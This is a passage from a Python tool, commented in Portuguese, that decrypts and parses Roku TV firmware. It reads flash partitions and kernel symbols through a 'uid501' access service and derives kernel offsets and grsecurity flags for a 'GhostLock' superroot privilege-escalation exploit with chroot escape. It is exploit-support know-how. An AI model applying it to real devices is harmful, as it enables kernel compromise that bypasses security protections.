                rec["sections"] = ch.get("sections", [])
                rec["warnings"] = ch.get("warnings", [])
                report["images"].append({"member": m.name, "format": ch.get("format"),
                                         "sections": ch.get("sections", []),
                                         "metadata": ch.get("metadata", {}),
                                         "warnings": ch.get("warnings", [])})
                for k in ch.get("kernels", []):
                    k["member"] = m.name
                    report["kernels"].append(k)
            elif m.name.endswith(".tar"):
                rec["note"] = "TAR aninhado (plugins); ignorado para kernel"
            elif head[8:16] == b"imgARMcC":
                pass
            else:
                rec["note"] = "membro sem kernel/container reconhecido (head=%s)" % head[:16].hex()
    report["members"] = members
    # marcar papel main/rescue usando manifest
    def _norm_member(s):
        return os.path.basename(str(s or "")).lstrip("./")
    main_member = _norm_member(manifest.get("/dev/mtd2"))
    rescue_member = None
    for k, v in manifest.items():
        if k.startswith("/dev/") and "Rescue" in k and isinstance(v, str):
            rescue_member = _norm_member(v)
    report["main_member"] = main_member
    report["rescue_member"] = rescue_member
    for k in report["kernels"]:
        mem = _norm_member(k.get("member"))
        if mem and mem == main_member and k.get("role") is None:
            k["role"] = "main"
        elif mem and mem == rescue_member and k.get("role") is None:
            k["role"] = "rescue"
    # metadados de build-info a partir do manifest/imagens/membros
    build_ids = set()
    build_infos = []
    for im in report["images"]:
        md = im.get("metadata", {}) or {}
        for bid in md.get("build_ids", []):
            build_ids.add(bid)
        if md.get("build_info"):
            build_infos.append(md["build_info"])
            if md["build_info"].get("id"):
                build_ids.add(md["build_info"]["id"])
    for k in report["kernels"]:
        for bid in k.get("kernel_info", {}).get("build_ids", []):
            build_ids.add(bid)
        md = k.get("aimage_metadata") or {}
        for bid in md.get("build_ids", []):
            build_ids.add(bid)
        if md.get("build_info"):
            build_infos.append(md["build_info"])
    if manifest.get("update_name"):
        mm = re.search(r"([A-Z0-9]{3}\.[0-9A-F]{8,}[A-Z])", manifest["update_name"])
        if mm:
            build_ids.add(mm.group(1))
    report["metadata"]["build_ids"] = sorted(build_ids)
    if build_infos:
        report["metadata"]["build_info"] = build_infos[0]
    if build_ids:
        ids = sorted(build_ids)
        main_id = next((x for x in ids if x.startswith("DDG.")), ids[0])
        report["metadata"]["build_info_id"] = main_id
    # hashes declarados no manifest (confere membros)
    checks = {}
    for k, v in manifest.items():
        m = re.match(r"^sha256\(([^)]+)\)$", k)
        if m:
            target = manifest.get(m.group(1)) or manifest.get(m.group(1).replace("/dev/", "/dev/mtd_"))
            checks[m.group(1)] = {"expected": v, "file": target}
    for c in checks.values():
        t = (c.get("file") or "").lstrip("./")
        for mem in members:
            if mem["name"] == t:
                c["actual"] = mem.get("sha256")
                c["match"] = mem.get("sha256") == c["expected"]
    report["manifest_checks"] = checks
    return report


def inspect_update_roku(path, outdir, log=print, keep_temp=False):
    """Analisa update.roku local (criptografado ou TAR/AImage/ELF direto)."""
    info = {"path": path, "size": os.path.getsize(path),
            "sha256": hash_file(path), "md5": hash_file(path, "md5"),
            "steps": [], "warnings": [], "kernels": [], "report": None}
    with open(path, "rb") as f:
        head = f.read(4096)
    if head[:4] == b"\x7fELF" or head[:4] == UIMAGE_MAGIC or head[8:16] == b"imgARMcC" or head[:2] == b"\x1f\x8b":
        rep = analyze_blob_recursive(head + open(path, "rb").read()[len(head):], origin=path, log=log)
        info["report"] = rep
        info["kernels"] = rep.get("kernels", [])
        info["format"] = rep.get("format")
        return info
    if _looks_like_tar(head):
        info["steps"].append("TAR em claro detectado")
        rep = inspect_tar_update(path, log=log, source_name=path)
        info["report"] = rep
        info["kernels"] = rep.get("kernels", [])
        info["format"] = "TAR"
        return info
    # possivel container externo AES-128-CBC
    info["steps"].append("conteudo externo nao e TAR/kernel claro; tentando AES-128-CBC (IV zero, chave publica Unixtract)")
    tmp = None
    try:
        tmp = _decrypt_update_to_temp(path, log=log)
        with open(tmp, "rb") as f:
            dh = f.read(4096)
        info["steps"].append("decriptado; assinatura inicial: %s" % dh[:32].hex())
        if _looks_like_tar(dh):
            info["steps"].append("TAR valido apos decriptar")
            rep = inspect_tar_update(tmp, log=log, source_name=path)
            rep["decrypted_tar_sha256"] = hash_file(tmp)
            rep["outer_format"] = "AES-128-CBC, IV zero, PKCS7, TAR"
            info["report"] = rep
            info["kernels"] = rep.get("kernels", [])
            info["format"] = "AES/TAR"
            return info
        else:
            rep = analyze_blob_recursive(open(tmp, "rb").read(), origin=path, log=log)
            info["report"] = rep
            info["kernels"] = rep.get("kernels", [])
            info["format"] = "AES/" + str(rep.get("format"))
            return info
    except Exception as e:
        info["warnings"].append("falha ao decriptar/extrair: %s" % e)
        info["instructions"] = ("Se o update.roku nao for extraido automaticamente, siga "
                                "docs/PORTING.md: extraia TAR/AImage/uImage (binwalk/unsquashfs/"
                                "uImage) e passe o kernel com --kernel. NUNCA faca flash/MTD/U-Boot.")
        return info
    finally:
        if tmp and not keep_temp:
            try:
                os.unlink(tmp)
            except Exception:
                pass


def inspect_local_file(path, outdir, log=print):
    """Analisa arquivo local: kernel/uImage/ELF/dump MTD/AImage/squashfs/update."""
    base = os.path.basename(path)
    size = os.path.getsize(path)
    with open(path, "rb") as f:
        head = f.read(4096)
    # update.roku criptografado (sem assinatura clara reconhecida)
    known_magic = (head[8:16] == b"imgARMcC" or head[:4] in (b"\x7fELF", UIMAGE_MAGIC) or
                   head[:2] == b"\x1f\x8b" or head[:4] in (b"hsqs", b"UBI#") or
                   head[:6] == b"\xfd7zXZ\x00" or head[:1] == b"\x5d" or
                   head[:4] == b"\x01\x90\x8f\xe2" or _looks_like_tar(head))
    if path.lower().endswith(".roku") and not known_magic:
        return inspect_update_roku(path, outdir, log=log)
    if known_magic or size <= 160 * 1024 * 1024:
        data = open(path, "rb").read()
        rep = analyze_blob_recursive(data, origin=path, log=log)
        return {"path": path, "file": base, "size": size, "sha256": sha256(data),
                "format": rep.get("format"), "report": rep, "kernels": rep.get("kernels", [])}
    info = inspect_update_roku(path, outdir, log=log)
    return info


# ---------------------------------------------------------------------------
# coleta via uid501 (compativel com fluxo anterior) + MTD read-only
# ---------------------------------------------------------------------------
def dump_mtd(c, summary, outdir, names, chunk_size=4 * 1024 * 1024,
             max_bytes=0, progress=True):
    """Le particoes MTD (somente leitura) via READCHUNK. NUNCA escreve/flasha."""
    mtd = summary["exec"].get("proc_mtd", {}).get("out", "")
    parts = {}
    for line in mtd.splitlines():
        m = re.match(r"^(mtd\d+):\s+([0-9a-fA-F]+)\s+([0-9a-fA-F]+)\s+\"([^\"]+)\"", line.strip())
        if m:
            parts[m.group(1)] = {"size": int(m.group(2), 16), "name": m.group(4)}
    by_name = {v["name"]: k for k, v in parts.items()}
    dumped = []
    chunk_size = max(1, min(8 * 1024 * 1024, int(chunk_size)))
    for want in names:
        dev = want if want in parts else by_name.get(want)
        if not dev:
            print("[mtd ] nao existe:", want)
            continue
        size = parts[dev]["size"]
        limit = min(size, max_bytes) if max_bytes else size
        path = "/dev/mtdblock_" + parts[dev]["name"]
        out = os.path.join(outdir, "mtd_%s_%s.bin" % (dev, parts[dev]["name"]))
        print("[mtd ] lendo %s (%s, %d bytes, limite %d) -> %s" % (
            path, parts[dev]["name"], size, limit, out))
        got_total = 0
        h_md5 = hashlib.md5()
        h_sha = hashlib.sha256()
        t0 = time.time()
        lastp = -1
        try:
            with open(out, "wb") as f:
                off = 0
                while off < limit:
                    n = min(chunk_size, limit - off)
                    d = c.readchunk(path, off, n)
                    if not d:
                        break
                    f.write(d)
                    h_md5.update(d)
                    h_sha.update(d)
                    off += len(d)
                    got_total += len(d)
                    if progress and limit >= 2 * chunk_size:
                        pct = int(100 * got_total / limit)
                        if pct >= lastp + 10:
                            lastp = pct
                            el = time.time() - t0
                            print("[mtd ] %3d%% %d/%d B (%.1f MB/s)" % (
                                pct, got_total, limit, (got_total / 1e6) / max(el, 0.001)))
                    if len(d) < n:
                        break
            rec = {"dev": dev, "name": parts[dev]["name"], "path": path,
                   "size": size, "limit": limit, "bytes": got_total, "file": out,
                   "md5": h_md5.hexdigest(), "sha256": h_sha.hexdigest(),
                   "seconds": round(time.time() - t0, 3), "method": "u501-READCHUNK read-only"}
            dumped.append(rec)
            print("[mtd ] ok %d/%d bytes md5=%s sha256=%s (%.1fs)" % (
                got_total, limit, rec["md5"], rec["sha256"], rec["seconds"]))
        except Exception as e:
            print("[mtd ] erro:", e)
            dumped.append({"dev": dev, "name": parts[dev]["name"], "error": str(e)})
    summary["mtd_dumps"] = dumped
    return dumped


def _read_u501_chunks(c, path, off, n, chunk_size):
    out = bytearray()
    while len(out) < n:
        want = min(chunk_size, n - len(out))
        d = c.readchunk(path, off + len(out), want)
        if not d:
            break
        out += d
        if len(d) < want:
            break
    return bytes(out)


def scan_mtd_kernel(c, summary, outdir, names, chunk_size=4 * 1024 * 1024,
                    max_bytes=0, progress=True, log=print, live_syms=None):
    """Extrai kernel(s) de particao MTD via uid501 READCHUNK read-only.

    Otimizado: se a particao comeca com AImage, le apenas cabecalhos de secao
    (256 B cada) e a secao do kernel (uImage); se nao, faz varredura streaming
    validando CRC32 de uImage. Retorna lista de candidatos (report + raw_kernel).
    """
    mtd = summary["exec"].get("proc_mtd", {}).get("out", "")
    parts = {}
    for line in mtd.splitlines():
        m = re.match(r"^(mtd\d+):\s+([0-9a-fA-F]+)\s+([0-9a-fA-F]+)\s+\"([^\"]+)\"", line.strip())
        if m:
            parts[m.group(1)] = {"size": int(m.group(2), 16), "name": m.group(4)}
    by_name = {v["name"]: k for k, v in parts.items()}
    chunk_size = max(1, min(8 * 1024 * 1024, int(chunk_size)))
    results = []
    for want in names:
        dev = want if want in parts else by_name.get(want)
        if not dev:
            log("[mtd ] nao existe: %s" % want)
            continue
        name = parts[dev]["name"]
        size = parts[dev]["size"]
        limit = min(size, max_bytes) if max_bytes else size
        path = "/dev/mtdblock_" + name
        t0 = time.time()
        bytes_read = 0
        info = {"dev": dev, "name": name, "path": path, "size": size, "limit": limit,
                "method": "u501-READCHUNK read-only", "sections": [], "kernels": [],
                "warnings": [], "role": "main" if name.lower() in ("firmware",) else
                ("rescue" if name.lower() == "rescue" else None)}
        try:
            st = c.stat(path)
            info["stat"] = st
            head = _read_u501_chunks(c, path, 0, min(256, limit), chunk_size)
            bytes_read += len(head)
            if len(head) >= 256 and head[8:16] == b"imgARMcC":
                log("[mtd ] %s: AImage detectado; lendo cabecalhos/secoes via uid501" % name)
                off = 0
                idx = 0
                while off + 256 <= limit:
                    hdr = _read_u501_chunks(c, path, off, 256, chunk_size)
                    bytes_read += len(hdr)
                    if len(hdr) < 256 or hdr[8:16] != b"imgARMcC":
                        break
                    f = struct.unpack_from("<15I", hdr, 0)
                    release, platform, kind, length, dlen, start, link, entry, flags, ts, host = f[4:]
                    sec = {"index": idx, "offset": "0x%x" % off, "kind": "0x%x" % kind,
                           "type": AIMAGE_TYPES.get(kind, "unknown"),
                           "length": "0x%x" % length, "data_length": "0x%x" % dlen,
                           "start": "0x%x" % start, "flags": "0x%x" % flags,
                           "encryption_field": (flags >> 6) & 7,
                           "timestamp": ts, "time_utc": utc_from_ts(ts)}
                    if length < 256 or off + length > limit or start < 0 or start >= length:
                        info["warnings"].append("secao invalida em 0x%x" % off)
                        break
                    info["sections"].append(sec)
                    if kind == 24:
                        plen = length - start
                        log("[mtd ] %s secao %d kind=0x18 uImage em 0x%x (%d B); READCHUNK kernel..." % (
                            name, idx, off + start, plen))
                        payload = _read_u501_chunks(c, path, off + start, plen, chunk_size)
                        bytes_read += len(payload)
                        sec["payload_sha256"] = sha256(payload)
                        try:
                            ui = parse_uimage(payload)
                            raw = ui.pop("raw_kernel")
                            ls = live_syms if info.get("role") == "main" else None
                            v = analyze_kernel_blob(raw, origin="%s:%s+0x%x" % (path, name, off + start),
                                                    role=info["role"], container="MTD AImage/uImage",
                                                    uimage_info=ui, log=log, live_syms=ls)
                            v["partition"] = name
                            info["kernels"].append(v)
                            log("[mtd ] kernel uImage OK: compressed=%s raw=%d sha256=%s" % (
                                ui.get("compression"), len(raw), v.get("raw_kernel_sha256", "")[:16]))
                        except Exception as e:
                            info["warnings"].append("uImage da secao %d rejeitado: %s" % (idx, e))
                    off += length
                    idx += 1
                if progress:
                    log("[mtd ] %s: %d secoes, %d kernel(s), %d bytes lidos via uid501 em %.1fs" % (
                        name, len(info["sections"]), len(info["kernels"]), bytes_read, time.time() - t0))
            else:
                # varredura streaming do blob/dump (somente READCHUNK, sem salvar particao)
                log("[mtd ] %s: sem AImage; varrendo uImages validos (limite %d B)" % (name, limit))
                overlap = 64
                buf = b""
                base_off = 0
                processed_hits = set()
                while base_off < limit:
                    n = min(chunk_size, limit - base_off)
                    chunk = _read_u501_chunks(c, path, base_off, n, chunk_size)
                    if not chunk:
                        break
                    bytes_read += len(chunk)
                    data = buf + chunk
                    data_base = base_off - len(buf)
                    i = 0
                    while True:
                        i = data.find(UIMAGE_MAGIC, i)
                        if i < 0:
                            break
                        abs_off = data_base + i
                        i += 1
                        if abs_off in processed_hits:
                            continue
                        processed_hits.add(abs_off)
                        try:
                            # le 64B + payload via READCHUNK (read-only)
                            hdr = _read_u501_chunks(c, path, abs_off, 64, chunk_size)
                            bytes_read += len(hdr)
                            if len(hdr) < 64:
                                continue
                            fields = struct.unpack(">IIIIIIIBBBB32s", hdr)
                            usize = fields[3]
                            if usize == 0 or usize > 64 * 1024 * 1024 or abs_off + 64 + usize > size:
                                raise ValueError("tamanho invalido")
                            # valida header CRC antes de ler payload
                            hb = bytearray(hdr); hb[4:8] = b"\0\0\0\0"
                            if zlib.crc32(hb) & 0xffffffff != fields[1]:
                                raise ValueError("header CRC invalido")
                            payload = _read_u501_chunks(c, path, abs_off + 64, usize, chunk_size)
                            bytes_read += len(payload)
                            ui = parse_uimage(hdr + payload)
                            raw = ui.pop("raw_kernel")
                            ls = live_syms if info.get("role") == "main" else None
                            v = analyze_kernel_blob(raw, origin="%s:%s+0x%x" % (path, name, abs_off),
                                                    role=info["role"], container="MTD uImage scan",
                                                    uimage_info=ui, log=log, live_syms=ls)
                            v["partition"] = name
                            ui["offset"] = "0x%x" % abs_off
                            info["kernels"].append(v)
                            log("[mtd ] kernel uImage valido em 0x%x (%s) via uid501" % (
                                abs_off, ui.get("name")))
                        except Exception as e:
                            if len(info["warnings"]) < 40:
                                info["warnings"].append("uImage magic 0x%x rejeitado: %s" % (abs_off, e))
                    # manter so ultimos 64 bytes para magic na fronteira
                    buf = data[-overlap:] if len(data) >= overlap else data
                    base_off += len(chunk)
                    if progress and limit >= 2 * chunk_size:
                        log("[mtd ] %s: %d/%d B lidos" % (name, min(base_off, limit), limit))
            info["bytes_read"] = bytes_read
            info["seconds"] = round(time.time() - t0, 3)
            results.append(info)
            summary.setdefault("mtd_scans", []).append({
                "dev": dev, "name": name, "path": path, "size": size,
                "method": info["method"], "bytes_read": bytes_read,
                "seconds": info["seconds"], "sections": info["sections"],
                "kernels": [{k: v for k, v in c.items() if k not in ("analysis", "kallsyms")}
                            for c in info["kernels"]],
                "warnings": info["warnings"],
            })
        except Exception as e:
            info["error"] = str(e)
            info["bytes_read"] = bytes_read
            results.append(info)
            log("[mtd ] erro em %s: %s" % (name, e))
    return results


def collect(host, port, outdir, get_libs=True, dump_mtd_names=None, scan_mtd_names=None,
            chunk_bytes=4 * 1024 * 1024, max_bytes=0, progress=True, artifacts=None,
            log=print):
    os.makedirs(outdir, exist_ok=True)
    c = U501Client(host, port)
    summary = {"host": host, "port": port, "banner": c.banner,
               "time": time.strftime("%Y-%m-%d %H:%M:%S"),
               "exec": {}, "files": {}, "access": {}, "kallsyms_symbols": {}}
    print("[u501]", c.banner)
    cmds = {
        "id": "id",
        "uname": "uname -a",
        "proc_version": "cat /proc/version",
        "build_plid": "cat /etc/BUILD_PLID 2>&1",
        "build_info": "cat /etc/build-info 2>&1",
        "cmdline": "cat /proc/cmdline 2>&1",
        "proc_mtd": "cat /proc/mtd 2>&1",
        "proc_modules": "head -n 40 /proc/modules 2>&1",
        "self_maps": "cat /proc/self/maps 2>&1 | head -n 20",
        "ls_root": "ls -la / 2>&1 | head -n 60",
        "ls_lib": "ls -la /lib/libBrightScript.so /lib/libc.so.6 2>&1",
        "root_proc": "for p in /proc/[0-9]*; do c=$(cat $p/comm 2>/dev/null); echo \"${p#/proc/} $c\"; done | head -n 40",
        "kptr": "cat /proc/sys/kernel/kptr_restrict 2>&1",
    }
    for k, cmd in cmds.items():
        try:
            out, rc = c.exec_cmd(cmd)
        except Exception as e:
            out, rc = "", -1
            summary["exec"][k] = {"rc": rc, "error": repr(e)}
            continue
        summary["exec"][k] = {"cmd": cmd, "rc": rc, "out": out[:4000]}
        open(os.path.join(outdir, "cmd_%s.txt" % k), "w").write(out)
        print("[cmd] %-14s rc=%s" % (k, rc))
    open(os.path.join(outdir, "proc_version.txt"), "w").write(
        summary["exec"].get("proc_version", {}).get("out", ""))
    open(os.path.join(outdir, "proc_cmdline.txt"), "w").write(
        summary["exec"].get("cmdline", {}).get("out", ""))
    open(os.path.join(outdir, "build_info.txt"), "w").write(
        summary["exec"].get("build_plid", {}).get("out", "") + "\n" +
        summary["exec"].get("build_info", {}).get("out", ""))

    paths = ["/proc/kcore", "/boot", "/proc/config.gz", "/proc/kallsyms",
             "/proc/iomem", "/proc/modules", "/proc/mtd", "/dev/mtd",
             "/dev/mtd0", "/dev/mtd0ro", "/dev/mtd1", "/dev/mtdblock0",
             "/dev/mtdblock_Firmware", "/dev/mtdblock_Rescue",
             "/dev/mtdblock_Boot", "/nvram", "/nvram/incoming", "/nvram/miragem"]
    for i in range(11):
        paths.append("/dev/mtd%d" % i)
        paths.append("/dev/mtdblock%d" % i)
    seen = set()
    for p in paths:
        if p in seen:
            continue
        seen.add(p)
        st = c.stat(p)
        acc = {"stat": st}
        if st.startswith("STAT") and ("type=chr" in st or "type=blk" in st):
            try:
                data = c.head(p, 32)
                acc["head_hex"] = data.hex()
                acc["head_ascii"] = "".join(chr(b) if 32 <= b < 127 else "." for b in data)
            except Exception as e:
                acc["head_error"] = str(e)
        summary["access"][p] = acc
        print("[stat]", p, "->", st[:90])

    live_syms = None
    files = ["/proc/version", "/proc/cmdline", "/etc/BUILD_PLID", "/etc/build-info",
             "/proc/kallsyms", "/proc/modules", "/proc/mtd", "/proc/self/maps"]
    if get_libs:
        files += ["/lib/libBrightScript.so", "/lib/libc.so.6"]
    for p in files:
        try:
            data = c.get(p)
        except Exception as e:
            summary["files"][p] = {"error": str(e)}
            print("[get ] %-28s ERRO %s" % (p, e))
            continue
        name = p.strip("/").replace("/", "_")
        fp = os.path.join(outdir, name)
        open(fp, "wb").write(data)
        rec = {"bytes": len(data), "md5": md5(data), "saved": fp}
        summary["files"][p] = rec
        print("[get ] %-28s %d bytes md5=%s" % (p, len(data), rec["md5"]))
        if p == "/proc/kallsyms":
            syms = parse_kallsyms(data.decode("latin-1", "replace"))
            live_syms = syms
            summary["kallsyms_symbols"] = {
                "count": len(syms),
                "targets": {k: ("0x%08x" % syms[n]) for k, names in SYMBOL_MAP.items()
                            for n in names if n in syms},
                "some": {n: ("0x%08x" % syms[n]) for n in [
                    "_stext", "init_cred", "init_task", "__per_cpu_offset",
                    "runqueues", "rb_erase", "current_chrooted", "tcp_wmem"] if n in syms},
            }
            open(os.path.join(outdir, "kallsyms_symbols.json"), "w").write(
                json.dumps({k: "0x%08x" % v for k, v in syms.items()}, indent=0))

    if dump_mtd_names:
        dump_mtd(c, summary, outdir, dump_mtd_names, chunk_size=chunk_bytes,
                 max_bytes=max_bytes, progress=progress)
    if scan_mtd_names:
        arts = scan_mtd_kernel(c, summary, outdir, scan_mtd_names, chunk_size=chunk_bytes,
                               max_bytes=max_bytes, progress=progress, log=log,
                               live_syms=live_syms)
        if artifacts is not None:
            artifacts.extend(arts)
    c.close()
    draft = build_draft(summary)
    open(os.path.join(outdir, "kernels.draft.json"), "w").write(json.dumps(draft, indent=2) + "\n")
    open(os.path.join(outdir, "collect.json"), "w").write(json.dumps(summary, indent=2) + "\n")
    print("[out ]", outdir)
    print("[out ] collect.json / kernels.draft.json")
    return summary


# ---------------------------------------------------------------------------
# montagem de kernels.json / port-report.json
# ---------------------------------------------------------------------------
def load_known_kernels(path=None):
    if not path:
        path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "kernels.json")
    try:
        return json.load(open(path)), path
    except Exception:
        return None, path


def compare_with_known(candidate, known=None):
    if not known:
        return None
    offs = candidate.get("analysis", {}).get("offsets", {})
    sr = candidate.get("analysis", {}).get("superroot", {})
    out = []
    for t in known.get("targets", []):
        ko = t.get("offsets", {})
        ks = t.get("superroot", {})
        matches = []
        mismatches = []
        missing = []
        fields = ["_stext", "init_cred", "tcp_wmem_data", "__per_cpu_offset", "runqueues",
                  "rq_curr", "rq_idle", "task_fs", "task_nsproxy", "task_real_cred",
                  "task_cred", "fs_root", "mnt_namespace_root", "rb_erase",
                  "current_chrooted", "page_offset", "task_size", "thread_size",
                  "ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops"]
        for k in fields:
            a = offs.get(k, "TODO")
            b = ko.get(k)
            if isinstance(a, int):
                a = "0x%x" % a
            if isinstance(b, int):
                b = "0x%x" % b
            if k in ("ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops") and b is None:
                continue
            if not isinstance(a, str) or a == "TODO":
                missing.append(k)
            elif str(a).lower() == str(b).lower():
                matches.append(k)
            else:
                mismatches.append({"field": k, "generated": str(a), "known": str(b)})
        sr_matches = []
        sr_mismatches = []
        for k in ["grsec_block", "grsec_lock"]:
            a = sr.get(k, "TODO")
            b = ks.get(k)
            if isinstance(a, int):
                a = "0x%x" % a
            if str(a).lower() == str(b).lower():
                sr_matches.append(k)
            else:
                sr_mismatches.append({"field": k, "generated": str(a), "known": str(b)})
        kflags = ks.get("flags", {})
        gflags = sr.get("flags", {})
        for f, expected in kflags.items():
            got = gflags.get(f)
            if isinstance(got, int):
                got = "0x%x" % got
            if got is None:
                sr_mismatches.append({"field": "flags." + f, "generated": None, "known": expected})
            elif str(got).lower() != str(expected).lower():
                sr_mismatches.append({"field": "flags." + f, "generated": got, "known": expected})
            else:
                sr_matches.append("flags." + f)
        out.append({
            "known_target": t.get("id"), "offsets_matches": matches,
            "offsets_mismatches": mismatches, "offsets_missing": missing,
            "superroot_matches": sr_matches, "superroot_mismatches": sr_mismatches,
            "exact_match": not mismatches and not missing and not sr_mismatches,
        })
    return out


GHOSTLOCK_V1_OFFSETS = [
    "_stext", "init_cred", "tcp_wmem_data", "__per_cpu_offset", "runqueues",
    "rq_curr", "rq_idle", "task_fs", "task_nsproxy", "task_real_cred",
    "task_cred", "fs_root", "mnt_namespace_root", "rb_erase",
    "current_chrooted", "page_offset", "task_size", "thread_size",
]
GHOSTLOCK_V2_OFFSETS = [
    "ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops",
]


def is_legacy_h536x_identity(tid, build, kernel):
    return (tid == "h536x-15.0.4.5537" and kernel == "4.9.118" and
            "04E05537A" in str(build or ""))


DEFAULT_H536X_MODEL_IDS = ["H536X", "PTV24G5YR2CP"]
DEFAULT_H536X_MODEL_NUMBERS = ["H536X"]
DEFAULT_H536X_MODEL_NAMES = ["PTV24G5YR2CP"]
DEFAULT_H536X_HW_MODELS = ["H000X"]
GENERIC_MODEL_IDS = {"", "?", "UNKNOWN", "UNKNOWNMODEL", "GENERIC", "ROKU",
                     "ROKUTV", "TV", "NONE", "N/A", "NA", "TODO", "DEFAULT",
                     "DEVICE", "MODEL", "MODELO", "UNNAMED"}


def _split_model_tokens(value):
    parts = []
    if isinstance(value, (list, tuple)):
        raw_items = list(value)
    elif isinstance(value, str):
        raw_items = re.split(r"[,/\s]+", value)
    elif value is None:
        raw_items = []
    else:
        raw_items = [value]
    for item in raw_items:
        s = str(item or "").strip().upper()
        if s in GENERIC_MODEL_IDS:
            continue
        for tok in re.split(r"[^A-Z0-9._-]+", s):
            if len(tok) >= 2 and tok not in GENERIC_MODEL_IDS and tok not in parts:
                parts.append(tok)
    return parts


def normalize_model_ids(value, model=None, model_numbers=None, model_names=None):
    """Lista normalizada de modelo (model_ids) para o alvo.

    H536X NAO pode ser aprovado por H000X/OS/build sozinhos: model_ids do
    H536X e' H536X/PTV24G5YR2CP; o par especifico vai em model_numbers/
    model_names (H000X fica so' em hw_models, informativo).
    """
    parts = _split_model_tokens(value)
    if not parts and model and str(model).strip().upper() not in GENERIC_MODEL_IDS:
        toks = _split_model_tokens(str(model))
        if any(t in ("H536X", "PTV24G5YR2CP") for t in toks):
            parts = list(DEFAULT_H536X_MODEL_IDS)
        else:
            parts = toks
    return parts


def normalize_target_model_fields(opts, model):
    opts = opts or {}
    model_tokens = _split_model_tokens(model)
    known_h536x = any(t in ("H536X", "PTV24G5YR2CP") for t in model_tokens) or any(
        t in ("H536X", "PTV24G5YR2CP") for t in _split_model_tokens(opts.get("model_ids") or opts.get("modelIds")))
    model_ids = normalize_model_ids(opts.get("model_ids") or opts.get("modelIds"), model,
                                    opts.get("model_numbers"), opts.get("model_names"))
    if any(t in ("H536X", "PTV24G5YR2CP") for t in model_ids):
        known_h536x = True
    model_numbers = _split_model_tokens(opts.get("model_numbers") or opts.get("modelNumbers"))
    if not model_numbers and known_h536x:
        model_numbers = list(DEFAULT_H536X_MODEL_NUMBERS)
    model_names = _split_model_tokens(opts.get("model_names") or opts.get("modelNames"))
    if not model_names and known_h536x:
        model_names = list(DEFAULT_H536X_MODEL_NAMES)
    hw_models = _split_model_tokens(opts.get("hw_models") or opts.get("hwModels"))
    if not hw_models and known_h536x:
        hw_models = list(DEFAULT_H536X_HW_MODELS)
    bad = {"G000X", "E450AC58R"}
    if known_h536x and (set(model_ids + model_numbers + model_names) & bad):
        raise ValueError("H536X nao pode incluir G000X/E450AC58R em model_ids/model_numbers/model_names")
    return model_ids, model_numbers, model_names, hw_models


def make_target_entry(candidate, opts=None, index=0):
    opts = opts or {}
    info = candidate.get("kernel_info", {})
    ana = candidate.get("analysis", {})
    offs = ana.get("offsets", {})
    sr = ana.get("superroot") or {}
    build = opts.get("build") or candidate.get("member") or ""
    suffix = ""
    if build and "." in build:
        suffix = build.split(".", 1)[1]
    # build-info alternativo (DDG.xxx)
    bids = info.get("build_ids", [])
    if not build and bids:
        build = bids[0]
    if not build:
        build = "TODO"
    osver = opts.get("os_version")
    if not osver:
        osver = "TODO (nao esta em claro no update/MTD; confirmar na TV)"
    model = opts.get("model") or "TODO"
    tid = opts.get("target_id")
    if not tid:
        safe_model = re.sub(r"[^a-z0-9]+", "-", model.lower()).strip("-")
        safe_build = re.sub(r"[^a-z0-9.]+", "-", build.lower()).strip("-")
        tid = "%s-%s" % (safe_model if safe_model and model != "TODO" else "novo-alvo", safe_build)
    # GhostLock explicito: v1 legacy = somente H536X 15.0.4.5537; v2 = demais alvos.
    kernel_ver = info.get("version") or "TODO"
    glv = opts.get("ghostlock_version")
    if glv is None:
        glv = 1 if is_legacy_h536x_identity(tid, build, kernel_ver) else 2
    if glv == 1:
        if not is_legacy_h536x_identity(tid, build, kernel_ver):
            raise ValueError("ghostlock_version=1 somente para h536x-15.0.4.5537/4.9.118/04E05537A")
        offset_keys = GHOSTLOCK_V1_OFFSETS
    elif glv == 2:
        if is_legacy_h536x_identity(tid, build, kernel_ver):
            raise ValueError("GhostLock v2 proibido no alvo legacy h536x-15.0.4.5537")
        offset_keys = GHOSTLOCK_V1_OFFSETS + GHOSTLOCK_V2_OFFSETS
    else:
        raise ValueError("ghostlock_version invalido: %r" % (glv,))
    # normaliza offsets
    norm_offs = {}
    for k in offset_keys:
        v = offs.get(k, "TODO")
        if isinstance(v, int):
            v = "0x%x" % v
        norm_offs[k] = v
    flags = sr.get("flags", {})
    norm_flags = {}
    for k, v in flags.items():
        norm_flags[k] = ("0x%x" % v) if isinstance(v, int) else str(v)
    grsec_block = sr.get("grsec_block", "TODO")
    grsec_lock = sr.get("grsec_lock", "TODO")
    if isinstance(grsec_block, int):
        grsec_block = "0x%x" % grsec_block
    if isinstance(grsec_lock, int):
        grsec_lock = "0x%x" % grsec_lock
    model_ids, model_numbers, model_names, hw_models = normalize_target_model_fields(opts, model)
    entry = {
        "id": tid,
        "ghostlock_version": glv,
        "model": model,
        "model_ids": model_ids,
        "model_numbers": model_numbers,
        "model_names": model_names,
        "hw_models": hw_models,
        "os": osver,
        "build": build,
        "build_suffix": opts.get("build_suffix") or suffix,
        "kernel": info.get("version") or "TODO",
        "arch": opts.get("arch") or "armv7",
        "kimage": (opts.get("kimage") or
                   "TODO: validar KASLR na TV (imagem estatica base=%s; _stext=%s)" % (
                       candidate.get("base", "TODO"), norm_offs.get("_stext", "TODO"))),
        "verified": list(opts.get("verified") or []),
        "offsets": norm_offs,
        "superroot": {
            "method": sr.get("method", "ghostlock-u32-write"),
            "grsec_block": grsec_block,
            "grsec_lock": grsec_lock,
            "apply": list(APPLY_FLAGS),
            "flags": norm_flags,
            "left_enabled": list(LEFT_ENABLED),
            "verified": list(opts.get("superroot_verified") or []),
            "lock_optional": bool(opts.get("lock_optional", False)),
            "note": opts.get("superroot_note") or (
                "offsets/flags derivados estaticamente por tools/fallback_kernel.py; "
                "NAO testados na TV. Validar read/root/chroot-escape/superroot em "
                "docs/PORTING.md e docs/SUPERROOT.md antes de considerar o alvo verificado."),
        },
    }
    if not entry["verified"]:
        entry["_draft"] = True
        entry["_unverified"] = True
    bi = (candidate.get("kernel_info", {}).get("build_info") or
          candidate.get("aimage_metadata", {}).get("build_info"))
    if bi:
        entry["build_info_image"] = bi
    if ana.get("todos"):
        entry["_todos"] = ana["todos"]
    return entry


def write_outputs(outdir, summary, candidates, inputs_report, opts=None, emit_json=None):
    os.makedirs(outdir, exist_ok=True)
    opts = opts or {}
    log = print
